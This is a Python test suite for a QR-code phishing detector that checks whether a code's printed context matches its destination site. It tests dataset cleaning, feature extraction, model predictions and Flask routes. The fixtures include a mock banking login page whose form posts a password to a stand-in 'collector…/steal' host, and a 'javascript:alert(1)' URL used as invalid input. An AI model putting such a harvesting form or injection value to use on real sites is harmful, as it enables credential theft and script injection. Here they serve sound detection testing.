"""Automated tests for Day 9 QCRCL dataset, features, ML model, and Flask integration.

Covers:
    - Dataset loading & metadata validation
    - Label validation & invalid label/URL cleaning
    - Duplicate sample detection
    - Label-free QCRCL feature extraction & stable feature ordering
    - Missing context & unknown destination handling (no forced prediction)
    - Model training & loading in isolated temp dir
    - Consistency prediction (Match vs Mismatch)
    - Invalid sample & missing model graceful handling
    - Flask HTML & JSON integration keeping Day 5 phishing model separate
"""

import io
import json
import sys
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import pandas as pd
import qrcode

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

import app as qcrcl_app
from modules.qcrcl_feature_extractor import (
    QCRCL_ALL_FEATURES,
    extract_qcrcl_features,
)
from modules.qcrcl_predictor import QCRCLConsistencyPredictor, get_qcrcl_predictor
from modules.website_content_analyzer import parse_html_content
from scripts.prepare_qcrcl_dataset import clean_and_validate_qcrcl_df
from scripts.train_qcrcl_model import _build_models, _build_xy

DATASET_CSV = PROJECT_ROOT / "data" / "qcrcl_context_route_dataset.csv"
META_JSON = PROJECT_ROOT / "data" / "qcrcl_dataset_metadata.json"

BANKING_HTML = """
<html>
<head><title>Online Banking Login - Netbanking</title></head>
<body>
  <p>Enter your bank account password and credit card details.</p>
  <form action="https://collector.example.net/steal" method="POST">
    <input type="password" name="pwd" />
  </form>
</body>
</html>
"""


def _make_qr_bytes(payload: str) -> io.BytesIO:
    qr = qrcode.QRCode(
        version=None,
        error_correction=qrcode.constants.ERROR_CORRECT_M,
        box_size=8,
        border=4,
    )
    qr.add_data(payload)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white").convert("RGB")
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    buf.seek(0)
    return buf


class Day9QCRCLModelTestCase(unittest.TestCase):
    """Test suite verifying Day 9 QCRCL dataset, model, and Flask integration."""

    def setUp(self):
        qcrcl_app.app.config["TESTING"] = True
        self.client = qcrcl_app.app.test_client()
        self.upload_dir = Path(qcrcl_app.app.config["UPLOAD_FOLDER"])
        self.existing_uploads = set(self.upload_dir.iterdir())

    def tearDown(self):
        for item in self.upload_dir.iterdir():
            if item not in self.existing_uploads and item.is_file():
                item.unlink(missing_ok=True)

    # ------------------------------------------------------------------
    # Dataset Loading, Cleaning & Label Validation
    # ------------------------------------------------------------------
    def test_dataset_and_metadata_exist_and_honestly_labeled(self):
        self.assertTrue(DATASET_CSV.exists())
        self.assertTrue(META_JSON.exists())
        df = pd.read_csv(DATASET_CSV)
        self.assertGreater(len(df), 50)
        self.assertTrue(set(df["context_destination_match"].unique()).issubset({-1, 0, 1}))
        self.assertTrue((df["sample_type"] == "synthetic").all())
        self.assertTrue((df["phishing_label"] == -1).all())

        with open(META_JSON, "r", encoding="utf-8") as fh:
            meta = json.load(fh)
        self.assertTrue(meta["is_synthetic"])
        self.assertFalse(meta["real_world_validated"])
        self.assertEqual(meta["split_metadata"]["group_family_overlap"], 0)

    def test_cleaning_removes_invalid_labels_urls_and_duplicates(self):
        raw = pd.DataFrame(
            [
                {
                    "sample_id": "1", "group_family": "f1",
                    "context_text": "Scan to view event", "context_purpose": "Event information",
                    "destination_url": "https://a.example.org/events", "destination_hostname": "a.example.org",
                    "destination_title": "Events", "destination_text": "Schedule",
                    "destination_purpose": "Event information", "url_risk_indicators": 0, "domain_risk_indicators": 0,
                    "redirect_indicators": "", "website_behavior_indicators": "", "website_content_available": 1,
                    "context_destination_match": 1, "mismatch_type": "exact_match",
                    "phishing_label": -1, "sample_source": "test", "sample_type": "synthetic",
                },
                {
                    "sample_id": "2", "group_family": "f1",
                    "context_text": "  scan to view event ", "context_purpose": "Event information",
                    "destination_url": "https://a.example.org/events/", "destination_hostname": "a.example.org",
                    "destination_title": "Events", "destination_text": "Schedule",
                    "destination_purpose": "Event information", "url_risk_indicators": 0, "domain_risk_indicators": 0,
                    "redirect_indicators": "", "website_behavior_indicators": "", "website_content_available": 1,
                    "context_destination_match": 1, "mismatch_type": "exact_match",
                    "phishing_label": -1, "sample_source": "test", "sample_type": "synthetic",
                },
                {
                    "sample_id": "3", "group_family": "f2",
                    "context_text": "Bad label", "context_purpose": "Banking",
                    "destination_url": "https://b.example.org/", "destination_hostname": "b.example.org",
                    "destination_title": "", "destination_text": "",
                    "destination_purpose": "Banking", "url_risk_indicators": 0, "domain_risk_indicators": 0,
                    "redirect_indicators": "", "website_behavior_indicators": "", "website_content_available": 1,
                    "context_destination_match": 99, "mismatch_type": "bad",
                    "phishing_label": -1, "sample_source": "test", "sample_type": "synthetic",
                },
                {
                    "sample_id": "4", "group_family": "f3",
                    "context_text": "Bad url", "context_purpose": "Payment",
                    "destination_url": "javascript:alert(1)", "destination_hostname": "",
                    "destination_title": "", "destination_text": "",
                    "destination_purpose": "Payment", "url_risk_indicators": 0, "domain_risk_indicators": 0,
                    "redirect_indicators": "", "website_behavior_indicators": "", "website_content_available": 0,
                    "context_destination_match": 0, "mismatch_type": "bad_url",
                    "phishing_label": -1, "sample_source": "test", "sample_type": "synthetic",
                },
            ]
        )
        cleaned, report = clean_and_validate_qcrcl_df(raw)
        self.assertEqual(report["duplicate_rows_removed"], 1)
        self.assertEqual(report["invalid_match_label_rows_removed"], 1)
        self.assertEqual(report["invalid_url_rows_removed"], 1)
        self.assertEqual(len(cleaned), 1)

    # ------------------------------------------------------------------
    # Feature Extraction & Ordering
    # ------------------------------------------------------------------
    def test_qcrcl_feature_extraction_label_free_and_ordered(self):
        for forbidden in ("context_destination_match", "mismatch_type", "phishing_label"):
            self.assertNotIn(forbidden, QCRCL_ALL_FEATURES)

        f = extract_qcrcl_features(
            context_text="Scan to register for a college event",
            context_purpose="Event registration",
            destination_title="Online Banking Login",
            destination_text="Enter your bank password",
            destination_purpose="Banking",
            website_behavior_indicators=["password_field", "login_content"],
            redirect_indicators=["https_downgrade", "hostname_changed"],
            website_content_available=1,
            url_risk_indicator_count=2,
            domain_risk_indicator_count=1,
        )
        self.assertEqual(f["purpose_high_conflict"], 1)
        self.assertEqual(f["purpose_exact_match"], 0)
        self.assertEqual(f["password_field_present"], 1)
        self.assertEqual(f["https_downgrade"], 1)
        self.assertEqual(f["redirect_hostname_changed"], 1)
        self.assertEqual(f["purpose_pair_type"], "high_conflict")
        self.assertEqual(list(f.keys()), QCRCL_ALL_FEATURES)

    # ------------------------------------------------------------------
    # Model Loading, Prediction, Missing Context & Error Handling
    # ------------------------------------------------------------------
    def test_saved_qcrcl_model_loads_and_predicts_match_vs_mismatch(self):
        predictor = get_qcrcl_predictor(force_reload=True)
        self.assertTrue(predictor.loaded, f"QCRCL model load failed: {predictor.load_error}")
        self.assertEqual(predictor.feature_names, QCRCL_ALL_FEATURES)

        match_res = predictor.predict_consistency(
            context_data={"context_available": True, "context_text": "Scan to view the event schedule."},
            context_purpose={"detected_purpose": "Event information"},
            destination_purpose={
                "detected_purpose": "Event information",
                "website_available": True,
                "behavior_indicators": [],
            },
            website_content={"website_title": "Annual Event Schedule", "meta_description": "Conference agenda"},
        )
        self.assertTrue(match_res["available"])
        self.assertEqual(match_res["predicted_class"], 1)
        self.assertEqual(match_res["predicted_label"], "Consistent (Match)")

        mismatch_res = predictor.predict_consistency(
            context_data={"context_available": True, "context_text": "Scan to register for a college event."},
            context_purpose={"detected_purpose": "Event registration"},
            destination_purpose={
                "detected_purpose": "Banking",
                "website_available": True,
                "behavior_indicators": ["password_field", "login_content", "external_form_action"],
            },
            website_content={"website_title": "Online Banking Login", "meta_description": "Enter bank password"},
        )
        self.assertTrue(mismatch_res["available"])
        self.assertEqual(mismatch_res["predicted_class"], 0)
        self.assertEqual(mismatch_res["predicted_label"], "Inconsistent (Mismatch)")

    def test_missing_context_and_unknown_destination_skip_ml(self):
        predictor = get_qcrcl_predictor()
        no_ctx = predictor.predict_consistency(
            context_data={"context_available": False, "context_text": ""},
            context_purpose={"detected_purpose": "Unknown purpose"},
            destination_purpose={"detected_purpose": "Banking", "website_available": True},
        )
        self.assertFalse(no_ctx["available"])
        self.assertEqual(no_ctx["predicted_label"], "Insufficient Evidence")

        no_dst = predictor.predict_consistency(
            context_data={"context_available": True, "context_text": "Scan for event"},
            context_purpose={"detected_purpose": "Event information"},
            destination_purpose={"detected_purpose": "Unknown purpose", "website_available": False},
        )
        self.assertFalse(no_dst["available"])
        self.assertEqual(no_dst["predicted_label"], "Insufficient Evidence")

    def test_missing_model_file_handled_gracefully(self):
        with tempfile.TemporaryDirectory() as td:
            p = QCRCLConsistencyPredictor(
                model_path=Path(td) / "missing.pkl",
                metadata_path=Path(td) / "missing.json",
            )
            self.assertFalse(p.loaded)
            res = p.predict_consistency(
                context_data={"context_available": True, "context_text": "event"},
                context_purpose={"detected_purpose": "Event information"},
                destination_purpose={"detected_purpose": "Banking"},
            )
            self.assertFalse(res["available"])
            self.assertEqual(res["predicted_label"], "Unavailable")

    def test_model_training_works_on_split_data(self):
        train_df = pd.read_csv(PROJECT_ROOT / "data" / "processed" / "qcrcl_train.csv")
        X, y = _build_xy(train_df)
        pipe = _build_models()["Logistic Regression"]
        pipe.fit(X, y)
        preds = pipe.predict(X.iloc[:5])
        self.assertEqual(len(preds), 5)

    # ------------------------------------------------------------------
    # Flask Integration & Fallback Test
    # ------------------------------------------------------------------
    def test_flask_integration_keeps_qcrcl_separate_from_phishing_model(self):
        url = "https://events.example.edu/login"
        mock_web = parse_html_content(
            BANKING_HTML, page_url=url, domain_suspicious=True, hostname_unusual=True
        )
        with patch("app.analyze_website_content", return_value=mock_web):
            resp = self.client.post(
                "/scan",
                data={
                    "qr_image": (_make_qr_bytes(url), "qcrcl_d9.png"),
                    "check_website_content": "1",
                    "manual_context": "Scan to register for a college event.",
                },
                content_type="multipart/form-data",
            )
        self.assertEqual(resp.status_code, 200)
        self.assertIn(b"QCRCL ML Consistency Model", resp.data)
        self.assertIn(b"Inconsistent (Mismatch)", resp.data)
        self.assertIn(b"Experimental", resp.data)

        # Ensure app still works cleanly if QCRCL model fails to load.
        missing_qcrcl = QCRCLConsistencyPredictor(
            model_path=Path("nonexistent_qcrcl.pkl"),
            metadata_path=Path("nonexistent_qcrcl.json"),
        )
        with patch("app.get_qcrcl_predictor", return_value=missing_qcrcl):
            api_resp = self.client.post(
                "/api/scan",
                data={"qr_image": (_make_qr_bytes("https://www.example.org"), "fallback.png")},
                content_type="multipart/form-data",
            )
        self.assertEqual(api_resp.status_code, 200)
        data = api_resp.get_json()["data"]
        self.assertFalse(data["qcrcl"]["ml_consistency"]["available"])
        self.assertTrue(data["ml_prediction"]["available"])


if __name__ == "__main__":
    unittest.main()
